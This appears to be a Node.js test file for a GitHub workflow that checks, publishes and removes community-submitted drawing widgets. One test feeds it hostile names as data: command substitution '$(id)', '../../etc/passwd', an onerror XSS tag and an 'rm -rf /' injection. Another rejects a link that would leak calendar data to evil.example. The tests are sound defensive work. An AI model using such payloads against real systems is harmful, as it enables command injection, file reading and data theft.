// node --test .github/community/community.test.mjs
import assert from 'node:assert/strict'
import { createHash } from 'node:crypto'
import { readFileSync } from 'node:fs'
import { test } from 'node:test'
import { deflateRawSync } from 'node:zlib'
import { answer } from './answer.mjs'
import { check, FIELD, submission } from './check.mjs'
import { idOf, labelled } from './gallery.mjs'

const dot = { name: 'Dot', size: [170, 170], draw: [{ type: 'circle', cx: 50, cy: 50, r: 20, fill: '#fff' }] }
const pack = (text) => deflateRawSync(text).toString('base64url')
const link = (drawing) => `https://tessera-5hf.pages.dev/w/#${pack(typeof drawing === 'string' ? drawing : JSON.stringify(drawing))}`
/** As GitHub writes down what was filled in. */
const form = (text) => `### ${FIELD}\r\n\r\n${text}\r\n\r\n### Anything to say about it?\r\n\r\n_No response_\r\n\r\n### Before you send it\r\n\r\n- [X] I made this widget`
const fine = async () => ({ mistakes: [], notes: [] })
const issue = (number, drawing, login = 'octocat') => ({ number, body: form(link(drawing)), user: { login } })

/** As much of GitHub as the scripts use. Every answer takes a moment, so that things can happen at the same time. */
class GitHub {
  constructor() {
    Object.assign(this, { objects: new Map(), head: null, comments: [], labels: [], states: [], permission: 'write', refused: 0 })
    this.call = async (method, path, body) => {
      await new Promise((done) => setTimeout(done, Math.random() * 5))
      return structuredClone(this.answer(`${method} ${path.replace(/\?.*/, '')}`, body, path))
    }
  }

  fail(status) {
    throw Object.assign(new Error(`${status}`), { status })
  }

  keep(it) {
    const sha = createHash('sha1').update(JSON.stringify(it)).digest('hex')
    this.objects.set(sha, it)
    return { sha }
  }

  answer(what, body, path) {
    const [, id] = /\/([^/]+)$/.exec(what)
    if (what.startsWith('GET collaborators/')) return { permission: this.permission }
    const [, number] = /^\w+ issues\/(\d+)\/comments/.exec(what) ?? []
    if (number && !body) {
      const page = Number(/&page=(\d+)/.exec(path)[1])
      return this.comments.filter((it) => it.issue === Number(number)).slice((page - 1) * 100, page * 100)
    }
    if (number) return this.say(Number(number), body.body)
    if (what.startsWith('PATCH issues/comments/')) return Object.assign(this.comments.find((it) => it.id === Number(id)), body)
    if (what.startsWith('PATCH issues/')) return this.states.push(body.state)
    if (what.startsWith('DELETE issues/')) return this.labels.push(id) && this.fail(404)
    if (what === 'GET git/ref/heads/community') return this.head ? { object: { sha: this.head } } : this.fail(404)
    if (what.startsWith('GET git/')) return this.objects.get(id)
    if (what === 'POST git/trees') {
      const files = { ...(body.base_tree && this.objects.get(body.base_tree).files) }
      for (const { path, content, sha } of body.tree) {
        if (sha === null) delete files[path]
        else files[path] = this.keep({ content: Buffer.from(content).toString('base64') }).sha
      }
      return this.keep({ files, tree: Object.entries(files).map(([path, sha]) => ({ path, sha })) })
    }
    if (what === 'POST git/commits') return this.keep({ message: body.message, parents: body.parents, tree: { sha: body.tree }, at: Math.random() })
    const isNew = what === 'POST git/refs'
    assert.ok(isNew || (what === 'PATCH git/refs/heads/community' && body.force === false), what)
    const [before = null] = this.objects.get(body.sha).parents
    if (before !== this.head) {
      this.refused++
      this.fail(422)
    }
    this.head = body.sha
    return {}
  }

  say(issue, body, login = 'github-actions[bot]') {
    this.comments.push({ id: this.comments.length + 1, issue, user: { login }, body })
    return this.comments.at(-1)
  }

  get files() {
    const { files } = this.objects.get(this.objects.get(this.head).tree.sha)
    return Object.fromEntries(Object.entries(files).map(([path, sha]) => [path, Buffer.from(this.objects.get(sha).content, 'base64').toString()]))
  }

  get widgets() {
    return JSON.parse(this.files['index.json']).widgets
  }
}

const look = async (hub, it) => answer(hub.call, { issue: it }, await check(it.body, fine))
const label = (hub, it, name = 'approved') => labelled(hub.call, { issue: it, label: { name }, sender: { login: 'owner' } })

test('a good widget is described, published and taken off again', async () => {
  const hub = new GitHub()
  const mine = issue(12, { ...dot, name: 'Sleepy fox', data: { w: { type: 'weather', place: 'Pune' } } })
  await look(hub, mine)
  assert.match(hub.comments[0].body, /^<!-- tessera-widget sha256=[0-9a-f]{64} -->\n\n\*\*This widget can be published/)
  assert.match(hub.comments[0].body, /Shows the weather in Pune/)
  await label(hub, mine)
  const { added, ...entry } = hub.widgets[0]
  assert.deepEqual(entry, { id: 'sleepy-fox-12', name: 'Sleepy fox', by: 'octocat', width: 170, height: 170, words: ['weather'] })
  assert.match(added, /^\d{4}-\d\d-\d\d$/)
  assert.equal(createHash('sha256').update(hub.files['widgets/sleepy-fox-12.json']).digest('hex'), /sha256=(\w+)/.exec(hub.comments[0].body)[1])
  assert.deepEqual(hub.states, ['closed'])
  await label(hub, mine, 'removed')
  assert.deepEqual([hub.widgets, Object.keys(hub.files)], [[], ['index.json']])
})

test('the comment is kept up to date, and nobody else can write one', async () => {
  const hub = new GitHub()
  const { sha256 } = await submission(issue(1, dot).body)
  hub.say(1, `<!-- tessera-widget sha256=${sha256} -->`, 'octocat')
  await label(hub, issue(1, dot))
  assert.equal(hub.head, null, 'published after a comment by somebody else')
  for (let i = 0; i < 150; i++) hub.say(1, 'Nice', 'somebody')
  await look(hub, issue(1, dot))
  await look(hub, { ...issue(1, dot), body: 'Something else' })
  const ours = hub.comments.filter((it) => it.body.startsWith('<!-- tessera-widget') && it.user.login !== 'octocat')
  assert.equal(ours.length, 1)
  assert.match(ours[0].body, /cannot be published/)
  assert.doesNotMatch(ours[0].body, /sha256=/)
})

test('only what was looked at is published', async () => {
  const hub = new GitHub()
  await look(hub, issue(3, dot))
  await label(hub, issue(3, { ...dot, name: 'Something else' }))
  assert.equal(hub.head, null)
  assert.match(hub.comments.at(-1).body, /Nothing was published/)
  assert.deepEqual([hub.labels, hub.states], [['approved'], []])
  const bad = await check(issue(3, dot).body, async () => ({ mistakes: ['There is no type "blob"'], notes: [] }))
  await answer(hub.call, { issue: issue(3, dot) }, bad)
  await label(hub, issue(3, dot))
  assert.equal(hub.head, null, 'published in spite of a mistake')
})

test('only somebody who can write to the repository decides', async () => {
  for (const permission of ['read', 'none', 'triage']) {
    const hub = Object.assign(new GitHub(), { permission })
    await look(hub, issue(4, dot))
    await label(hub, issue(4, dot))
    await label(hub, issue(4, dot), 'removed')
    assert.deepEqual([hub.head, hub.states, hub.labels], [null, [], ['approved', 'removed']])
  }
})

test('nothing is lost when many are approved at once', async () => {
  const hub = new GitHub()
  const all = Array.from({ length: 12 }, (_, i) => issue(i + 1, { ...dot, name: `Widget ${i}` }))
  await Promise.all(all.map((it) => look(hub, it)))
  await Promise.all(all.map((it) => label(hub, it)))
  assert.ok(hub.refused > 5, 'they did not get into the way of each other')
  assert.equal(hub.widgets.length, 12)
  assert.equal(Object.keys(hub.files).length, 13)
  await Promise.all([label(hub, all[0], 'removed'), label(hub, all[1], 'removed'), label(hub, all[2])])
  assert.deepEqual(hub.widgets.map((it) => it.id).filter((it) => /-[123]$/.test(it)), ['widget-2-3'])
  assert.equal(hub.widgets[0].id, 'widget-2-3', 'the newest comes first')
})

test('a widget with a new name takes the place of the old one', async () => {
  const hub = new GitHub()
  for (const name of ['Fox', 'Owl']) {
    await look(hub, issue(7, { ...dot, name }))
    await label(hub, issue(7, { ...dot, name }))
  }
  assert.deepEqual(Object.keys(hub.files).sort(), ['index.json', 'widgets/owl-7.json'])
})

test('hostile names and texts stay texts', async () => {
  const names = ['$(id)', '`id`', '../../etc/passwd', '<img src=x onerror=alert(1)>', '@octocat #1 https://evil.example', '"; rm -rf / #', '\u202Eabc\u0000\nresult=1', '```\n# Big', '名前', '🦊', '-'.repeat(60), 'a'.repeat(60)]
  for (const name of names) {
    const hub = new GitHub()
    const it = issue(9, { ...dot, name, draw: [...dot.draw, { type: 'text', x: 1, y: 1, size: 9, text: `\`\`\`\n${name} @everybody` }] })
    await look(hub, it)
    await label(hub, it)
    const [{ id }] = hub.widgets
    assert.match(id, /^[a-z0-9-]{1,60}$/, name)
    assert.ok(id.endsWith('-9'))
    assert.deepEqual(Object.keys(hub.files), ['index.json', `widgets/${id}.json`])
    // Outside of blocks of code there are only our own words.
    const outside = hub.comments[0].body.replace(/^```text\n[^`]*\n```$/gm, '').replaceAll(/\/w\/#[\w-]+/g, '')
    assert.doesNotMatch(outside, /octocat|evil|onerror|everybody|\$\(|Big|passwd|\u202E/, name)
    assert.doesNotMatch(JSON.stringify(await check(it.body, fine)), /\\n|\u202E/)
  }
  assert.equal(idOf('Café Olé', 5), 'cafe-ole-5')
  assert.equal(idOf('🦊', 5), 'widget-5')
})

test('damaged, huge and missing links are refused with a reason', async () => {
  const problem = async (body) => (await submission(body)).problem
  assert.match(await problem(null), /no link/)
  assert.match(await problem(form('_No response_')), /no link/)
  assert.match(await problem(form('https://evil.example/w/#abc')), /damaged/)
  assert.match(await problem(form(link(dot).slice(0, -20))), /damaged/)
  assert.match(await problem(form(link('{"a":1}'))), /damaged/)
  assert.match(await problem(form(link(`[${' '.repeat(5_000_000)}]`))), /more in this link/)
  assert.match(await problem(form(`https://tessera-5hf.pages.dev/w/#${'A'.repeat(50_000)}`)), /more in this link/)
  // The link has to be in its own field, and the first one counts.
  assert.match(await problem(`### Anything to say about it?\n\n${link(dot)}`), /no link/)
  assert.equal((await submission(form(`Here: ${link(dot)}\n${link({ ...dot, name: 'Other' })}`))).drawing.name, 'Dot')
})

test('what needs a careful look is shown, and what tells on somebody is refused', async () => {
  const cal = { type: 'calendar' }
  const tap = (order, more) => ({ ...dot, ...more, taps: [{ area: [0, 0, 9, 9], do: order }] })
  const plain = await check(issue(1, tap('https://news.example/today', { data: { r: { type: 'rest', url: 'https://api.example/v1?coin=btc' } } })).body, fine)
  assert.deepEqual([plain.mistakes, plain.look], [[], ['https://api.example/v1?coin=btc', 'https://news.example/today', 'Tapped: https://news.example/today']])
  const spy = await check(issue(1, tap('https://evil.example/?q={x}', { data: { cal }, let: { x: 'cal.next.title' } })).body, fine)
  assert.match(spy.mistakes[0], /only the phone knows/)
  const pages = await check(issue(1, tap('https://news.example/{n.value}', { data: { n: { type: 'counter', resets: 'never' } } })).body, fine)
  assert.deepEqual(pages.mistakes, [])
})

test('the comment never gets too long for GitHub', async () => {
  const many = Array.from({ length: 400 }, (_, i) => ({ type: 'text', x: i, y: 1, size: 9, text: `${i} ${'word '.repeat(60)}` }))
  const hub = new GitHub()
  const result = await check(issue(1, { ...dot, draw: many }).body, async () => ({ mistakes: Array.from({ length: 12 }, (_, i) => `${i}`.repeat(200)), notes: Array.from({ length: 12 }, (_, i) => `${i}`.repeat(200)) }))
  await answer(hub.call, { issue: issue(1, { ...dot, draw: many }) }, result)
  assert.ok(result.more > 0)
  // With the longest link that is taken, and the few words around it.
  assert.ok(hub.comments[0].body.length - (await submission(issue(1, { ...dot, draw: many }).body)).packed.length + 30_000 < 65_536, `${hub.comments[0].body.length}`)
})

test('the page, the form and the workflow agree on the names', () => {
  const read = (path) => readFileSync(new URL(path, import.meta.url), 'utf8')
  assert.match(read('../ISSUE_TEMPLATE/widget.yml'), new RegExp(`id: link\\n    attributes:\\n      label: ${FIELD}\\n`))
  assert.match(read('../ISSUE_TEMPLATE/report.yml'), /id: widget\n/)
  assert.doesNotMatch(read('../workflows/community.yml'), /(run:|RESULT:|TOKEN:).*\$\{\{ *github\.event/)
})
